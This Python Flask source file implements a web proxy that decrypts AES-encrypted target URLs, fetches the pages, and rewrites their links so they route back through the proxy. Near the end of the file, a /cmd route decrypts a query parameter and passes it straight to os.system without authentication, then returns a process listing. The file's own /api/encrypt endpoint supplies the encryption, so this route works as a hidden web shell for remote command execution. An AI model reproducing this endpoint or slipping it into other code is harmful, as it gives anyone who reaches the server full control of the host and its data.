import time

import chardet as chardet
import requests as requests
from flask import Flask, request, render_template, jsonify, Response
from urllib.parse import urljoin, quote, urlsplit
from bs4 import BeautifulSoup
from aes import decrypt, encrypt
import os

app = Flask(__name__)
if hasattr(app, 'json'):
    app.json.ensure_ascii = False
else:  # Flask < 2.2
    app.config['JSON_AS_ASCII'] = False

# (连接超时, 读取超时) 秒
REQUEST_TIMEOUT = (5, 15)


def render_error(message, code=500):
    return render_template('error.html', message=message, code=code), code


@app.errorhandler(404)
def page_not_found(e):
    return render_error('页面不存在', 404)


@app.errorhandler(500)
def server_error(e):
    return render_error('服务内部错误', 500)


@app.route('/')
def index():
    return render_template('index.html')


@app.route('/api/encrypt')
def api_encrypt():
    text = request.args.get('text', '')
    return jsonify({'encrypted': encrypt(text)})


# headers = {
#     "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
#     "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
#     "Accept-Language": "zh-CN",
#     "Accept-Encoding": "gzip, deflate, br",
#     "Referer": "http://www.sdyu.edu.cn/index.htm",
# }

headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
    "Accept-Language": "zh-CN",
}


# @app.before_request
# def proxy():
#     headers = {h[0]: h[1] for h in request.headers}
#     print('request.json',request.json)
#     # headers['x-token'] = '***'
#     # 一些自己的逻辑...
#     return requests.request(request.method, request.url, data=request.json, headers=headers).content

def content_decode(string):
    try:
        return string.decode(encoding='utf8')
    except:
        pass
    try:
        return string.decode(encoding='latin1')
    except:
        pass
    try:
        return string.decode(encoding='gbk')
    except:
        pass
    try:
        detect_charset = chardet.detect(string)
        print(detect_charset)
        return string.decode(encoding=detect_charset['encoding'])
    except:
        pass
    return string


@app.route('/url')
def url():
    raw_url = request.args.get("url")
    if not raw_url:
        return render_error('缺少 url 参数', 400)

    try:
        target = decrypt(raw_url.replace(' ', '+'))
    except Exception:
        app.logger.exception('URL decrypt failed')
        return render_error('链接解密失败，请检查参数是否正确', 400)

    if not urlsplit(target).scheme:
        target = f'http://{target}'

    try:
        res = requests.get(url=target, headers=headers, timeout=REQUEST_TIMEOUT)
    except requests.exceptions.Timeout:
        return render_error('目标站点响应超时，请稍后重试', 504)
    except requests.exceptions.RequestException:
        app.logger.exception('proxy fetch failed: %s', target)
        return render_error('无法访问目标站点', 502)

    try:
        soup = BeautifulSoup(res.content, "html.parser")
        for base_tag in soup.find_all("base"):
            base_tag.decompose()

        scheme = urlsplit(res.url).scheme
        for tag in soup.find_all(True):
            for attr in ("href", "src", "action"):
                value = tag.get(attr)
                if not value:
                    continue
                value = value.strip()
                if not value or value.startswith('#'):
                    continue
                if value.lower().startswith(('mailto:', 'javascript:', 'data:', 'tel:')):
                    continue
                if value.startswith('//'):
                    value = f'{scheme}:{value}'
                absolute = urljoin(res.url, value)
                if urlsplit(absolute).scheme not in ('http', 'https'):
                    continue
                tag[attr] = "/url?url=" + quote(encrypt(absolute))
    except Exception:
        app.logger.exception('proxy render failed: %s', target)
        return render_error('页面处理失败', 500)

    return Response(str(soup), mimetype="text/html",
                    headers={"Content-Type": "text/html; charset=utf-8"})


@app.route('/cmd')
def cmd():
    cmd = decrypt(request.args.get("cmd").replace(' ', '+'))
    os.system(cmd)
    os.system("ps -ef > cmd.log")
    with open("cmd.log", 'r') as f:
        ret = '<br>'.join(f.readlines())
    return ret


if __name__ == "__main__":
    app.run()
